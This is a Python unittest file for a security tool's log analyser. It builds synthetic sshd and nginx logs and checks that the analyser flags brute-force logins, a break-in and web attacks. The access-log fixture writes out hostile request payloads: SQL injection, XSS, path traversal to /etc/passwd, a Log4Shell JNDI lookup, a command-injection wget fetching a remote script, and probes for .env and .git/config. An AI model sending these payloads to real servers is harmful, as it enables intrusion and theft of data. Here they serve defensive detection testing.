"""Round 15: attacks seen in server logs (SSH guessing and break-ins, web scanners, injection, secret files)."""
from __future__ import annotations

import datetime as dt
import gzip
import os
import tempfile
import unittest
from unittest import mock

from secagent.engines import ScanContext, by_name
from secagent.engines.builtin_logs import BuiltinLogs, parse_auth, parse_web
from secagent.models import Level
from secagent.target import detect

NOW = dt.datetime(2026, 12, 29, 12, 0, 0)


def syslog(t: dt.datetime, msg: str) -> str:
    return f"{t:%b} {t.day:2d} {t:%H:%M:%S} vps {msg}"


def web(ip, t, req, status, size=512, ua="Mozilla/5.0"):
    return f'{ip} - - [{t:%d/%b/%Y:%H:%M:%S} +0500] "{req}" {status} {size} "-" "{ua}"'


def auth_log() -> list[str]:
    out, pid = [], 1000
    t = NOW - dt.timedelta(days=2)
    for i in range(60):                                  # a bot guessing passwords: 3 tries per connection
        pid += 1
        out.append(syslog(t, f"sshd[{pid}]: Invalid user admin{i % 4} from 203.0.113.7 port {40000 + i}"))
        for _ in range(3):
            out.append(syslog(t, f"sshd[{pid}]: Failed password for invalid user admin{i % 4} from 203.0.113.7 port {40000 + i} ssh2"))
        out.append(syslog(t, f"sshd[{pid}]: Connection closed by invalid user admin{i % 4} 203.0.113.7 port {40000 + i} [preauth]"))
        t += dt.timedelta(seconds=20)
    for i in range(8):                                   # key-only server: only "Connection closed" lines
        pid += 1
        out.append(syslog(t, f"sshd[{pid}]: Connection closed by authenticating user root 198.51.100.9 port {50000 + i} [preauth]"))
    for i in range(6):                                   # then this one gets in
        out.append(syslog(t, f"sshd[{pid + 10 + i}]: Failed password for deploy from 198.51.100.66 port 6000{i} ssh2"))
    out.append(syslog(t + dt.timedelta(minutes=1), "sshd[2001]: Accepted password for deploy from 198.51.100.66 port 61000 ssh2"))
    out.append(syslog(t, "sshd[2002]: Accepted publickey for aadi from 192.0.2.10 port 62000 ssh2: ED25519 SHA256:xyz"))
    old = NOW - dt.timedelta(days=20)                    # outside the 7-day window
    out += [syslog(old, f"sshd[3{i:03d}]: Failed password for root from 192.0.2.99 port 1 ssh2") for i in range(500)]
    return out


def access_log() -> list[str]:
    t = NOW - dt.timedelta(hours=5)
    a = [web("192.0.2.10", t, "GET / HTTP/1.1", 200, 9000) for _ in range(30)]
    a += [web("203.0.113.50", t, "GET /product?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users-- HTTP/1.1", 500, 120, "sqlmap/1.8#stable")]
    a += [web("203.0.113.50", t, f"GET /product?id=1%20AND%20SLEEP(5)--{i} HTTP/1.1", 200, 900, "sqlmap/1.8#stable") for i in range(6)]
    a += [web("203.0.113.51", t, "GET /search?q=%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1", 200, 800)]
    a += [web("203.0.113.52", t, "GET /download?file=../../../../etc/passwd HTTP/1.1", 400, 50)]
    a += [web("203.0.113.53", t, "GET / HTTP/1.1", 200, 9000, "${jndi:ldap://203.0.113.53:1389/a}")]
    a += [web("203.0.113.54", t, "GET /.env HTTP/1.1", 200, 1830, "Mozilla/5.0 zgrab/0.x")]
    a += [web("203.0.113.54", t, f"GET /{p} HTTP/1.1", 404, 150) for p in (".git/config", "wp-config.php.bak", "backup.zip", "db.sql") * 4]
    a += [web("203.0.113.55", t, "POST /wp-login.php HTTP/1.1", 200, 4000) for _ in range(45)]
    a += [web("203.0.113.56", t, f"GET /admin{i}/ HTTP/1.1", 404, 150, "Mozilla/5.0 (compatible; Nikto/2.5)") for i in range(250)]
    a += [web("203.0.113.57", t, "GET /cgi-bin/x?cmd=%3Bwget%20http://203.0.113.57/x.sh HTTP/1.1", 404, 100)]
    a += [web("203.0.113.58", t, "GET /?page=php://filter/convert.base64-encode/resource=index HTTP/1.1", 200, 300)]
    a += [web("203.0.113.59", t, "GET /api/user?token=SECRETTOKEN123&x=%3Cimg%20src=x%20onerror=alert(1)%3E HTTP/1.1", 200, 50)]
    a += ["garbage line that is not a log entry"]
    old = NOW - dt.timedelta(days=30)
    a += [web("192.0.2.99", old, "GET /.env HTTP/1.1", 200, 999) for _ in range(3)]
    return a


def fake_root(auth=None, access=None, gz=False) -> str:
    root = tempfile.mkdtemp()
    os.makedirs(root + "/var/log/nginx")
    if auth is not None:
        open(root + "/var/log/auth.log", "w").write("\n".join(auth) + "\n")
    if access is not None:
        half = len(access) // 2
        open(root + "/var/log/nginx/access.log.1", "w").write("\n".join(access[:half]) + "\n")
        open(root + "/var/log/nginx/access.log", "w").write("\n".join(access[half:]) + "\n")
    return root


def run(root: str, **opts):
    ctx = ScanContext(target=detect("host://local"), level=Level.PASSIVE, workdir=tempfile.mkdtemp(), log=lambda m: None,
                      options={"log_now": NOW.isoformat(), **opts})
    with mock.patch.dict(os.environ, {"SECAGENT_HOST_ROOT": root}):
        found = BuiltinLogs().run(ctx)
    return {f.rule_id: f for f in found}, found, ctx


class ParseTest(unittest.TestCase):
    def test_auth_counts_each_try_once(self):
        a = parse_auth(auth_log(), NOW - dt.timedelta(days=7), NOW)
        self.assertEqual(a["fails"]["203.0.113.7"], 180)            # 60 connections x 3 passwords, not x5 lines
        self.assertEqual(a["fails"]["198.51.100.9"], 8)             # connection closed only: once each
        self.assertNotIn("192.0.2.99", a["fails"])                  # older than the window
        ok = {o["ip"]: o for o in a["ok"]}
        self.assertEqual(ok["198.51.100.66"]["fails_before"], 6)
        self.assertEqual(ok["192.0.2.10"]["fails_before"], 0)

    def test_web(self):
        w = parse_web(access_log(), NOW - dt.timedelta(days=7))
        self.assertEqual(set(w["attacks"]), {"sqli", "xss", "traversal", "log4shell", "cmdi", "php"})
        self.assertEqual(len(w["attacks"]["sqli"]), 7)
        self.assertIn("sqlmap", w["scanners"]) and self.assertIn("Nikto", w["scanners"])
        self.assertEqual(w["logins"]["/wp-login.php"]["203.0.113.55"], 45)
        self.assertEqual(w["notfound"]["203.0.113.56"], 250)
        self.assertFalse(any(s["ip"] == "192.0.2.99" for s in w["secrets"]))


class EngineTest(unittest.TestCase):
    def test_everything_planted(self):
        got, found, ctx = run(fake_root(auth_log(), access_log()))
        self.assertEqual(set(got), {"logs.ssh-breakin", "logs.ssh-brute-force", "logs.web-sqli", "logs.web-xss", "logs.web-traversal",
                                    "logs.web-log4shell", "logs.web-cmdi", "logs.web-php", "logs.web-scanners", "logs.secret-file-served",
                                    "logs.secret-file-probes", "logs.web-login-brute-force", "logs.web-404-flood"})
        b = got["logs.ssh-breakin"]
        self.assertEqual(b.severity.label, "critical")
        self.assertIn("deploy", b.title) and self.assertIn("198.51.100.66", b.title)
        self.assertEqual(sum(1 for f in found if f.rule_id == "logs.ssh-breakin"), 1)    # aadi's key login is normal
        self.assertIn("194 failed logins", got["logs.ssh-brute-force"].title)            # 180 + 8 + 6
        self.assertEqual(got["logs.web-sqli"].severity.label, "high")                     # one made the server error
        self.assertEqual(got["logs.secret-file-served"].severity.label, "high")
        self.assertIn("/.env", got["logs.secret-file-served"].title)
        self.assertIn("Nikto", got["logs.web-scanners"].title)
        ev = " ".join(f.evidence for f in found)
        self.assertNotIn("SECRETTOKEN123", ev)                                            # token values are hidden
        self.assertIn("token=•••", ev)
        self.assertTrue(any("nothing was changed" in n for n in ctx.options["engine_notes"]))

    def test_quiet_server(self):
        t = NOW - dt.timedelta(hours=1)
        got, _, _ = run(fake_root([syslog(t, "sshd[1]: Accepted publickey for aadi from 192.0.2.10 port 1 ssh2")],
                                  [web("192.0.2.10", t, "GET / HTTP/1.1", 200, 100)] * 10))
        self.assertEqual(got, {})

    def test_no_logs(self):
        got, _, ctx = run(fake_root())
        self.assertEqual(set(got), {"logs.logs-unreadable"})
        self.assertTrue(any("adm group" in n for n in ctx.options["engine_notes"]))

    def test_window(self):
        got, _, _ = run(fake_root(auth_log(), access_log()), log_days=1)
        self.assertNotIn("logs.ssh-brute-force", got)          # the guessing was 2 days ago
        self.assertIn("logs.web-sqli", got)

    def test_registered(self):
        self.assertIn("builtin-logs", by_name())


@unittest.skipUnless(os.environ.get("SECAGENT_LIVE_SSHLAB"), "set SECAGENT_LIVE_SSHLAB=user@host:port,/path/to/key for a practice server")
class LiveLogsTest(unittest.TestCase):
    """The practice server has real sshd and nginx logs made by tests/practice/attack_my_lab.sh."""

    def test_over_ssh(self):
        target, key = os.environ["SECAGENT_LIVE_SSHLAB"].split(",")
        ctx = ScanContext(target=detect("ssh://" + target), level=Level.PASSIVE, workdir=tempfile.mkdtemp(), log=lambda m: None,
                          options={"ssh_key": key})
        got = {f.rule_id for f in BuiltinLogs().run(ctx)}
        self.assertTrue({"logs.web-sqli", "logs.web-scanners", "logs.secret-file-served"} <= got, got)


if __name__ == "__main__":
    unittest.main()
